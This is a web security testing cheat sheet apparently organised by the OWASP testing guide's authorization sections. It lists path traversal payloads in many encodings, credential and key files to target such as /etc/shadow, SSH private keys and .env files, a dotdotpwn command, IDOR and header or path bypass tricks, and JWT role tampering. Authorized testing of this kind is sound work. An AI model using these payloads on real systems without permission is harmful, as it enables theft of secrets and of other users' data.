# Authorization Testing — WSTG-ATHZ (01–04)

## ATHZ-01: Directory Traversal / File Include

### Path Traversal Payloads
```
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd   (double encoding)
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd   (Unicode)
..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd   (fullwidth slash)
/etc/passwd%00.jpg   (null byte — older systems)
```

### Windows Paths
```
..\..\..\..\windows\win.ini
..%5c..%5c..%5cwindows%5cwin.ini
....\\....\\....\\windows\\win.ini
```

### Interesting Files to Read
```
# Linux
/etc/passwd
/etc/shadow (if readable — critical)
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/var/log/nginx/access.log
~/.bash_history
~/.ssh/id_rsa

# Windows
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\Users\<user>\Desktop\

# Application
/app/config/database.yml
/app/.env
/app/config/secrets.yml
/app/wp-config.php
```

### Tools
```bash
dotdotpwn -m http -h target.com -f /etc/passwd
```

---

## ATHZ-02: Authorization Schema Bypass

### Horizontal Privilege Escalation
Access another user's data by changing identifiers:
```
GET /api/users/123/profile    → GET /api/users/124/profile
GET /orders?user_id=123       → GET /orders?user_id=124
POST /api/transfer {"from": "myaccount"} → {"from": "theiraccount"}
```

### Vertical Privilege Escalation
Access admin functions as regular user:
```
GET /admin/users                  (direct access)
POST /api/users/create            (admin-only API)
PUT /api/users/123/role           (modify own role)
```

### Testing Methodology
1. Log in as User A, capture all requests
2. Log in as User B, replay User A's requests with User B's session
3. Compare responses — if User B gets User A's data, IDOR exists
4. Test with no authentication (remove session cookie entirely)

### Bypass Techniques
```
# Parameter manipulation
?role=admin
?isAdmin=true
?access_level=9

# Header manipulation
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1

# Path manipulation
/admin → /ADMIN (case variation)
/admin → /admin/ (trailing slash)
/admin → /admin%20 (space)
/admin → /admin%2e (dot)
/admin → /./admin/./
/admin → /admin..;/ (Tomcat-specific)
```

### Tools
- Burp Authorize extension (automated IDOR testing)
- Burp AuthMatrix

---

## ATHZ-03: Privilege Escalation

### Test
- Modify role/privilege parameters in profile update requests
- Access admin API endpoints with regular user token
- Modify JWT claims (role, admin, permissions)
- Test function-level access control (not just data-level)

### JWT Privilege Escalation
```json
// Original token payload
{"user_id": 123, "role": "user"}

// Modified
{"user_id": 123, "role": "admin"}
```

---

## ATHZ-04: Insecure Direct Object References (IDOR)

### Where to Look
- User profile endpoints: `/api/users/{id}`
- File download: `/download?file_id=123`
- Order details: `/orders/{order_id}`
- Messages: `/messages/{msg_id}`
- Settings: `/settings/{user_id}`
- Documents: `/documents/{doc_id}`
- Any endpoint with sequential or guessable identifiers

### Testing Steps
1. Note all object references (IDs, filenames, keys)
2. Try incrementing/decrementing numeric IDs
3. Try other users' IDs (if you know them)
4. Try UUIDs from other contexts
5. Try IDOR in POST/PUT/DELETE (not just GET)
6. Try IDOR in export/download functions
7. Try IDOR with encoded values (base64-decode, modify, re-encode)

### Bypass UUID IDOR
- UUIDs may be leaked in other responses
- Check API responses for references to other users' UUIDs
- Check WebSocket messages, email notifications, PDF metadata
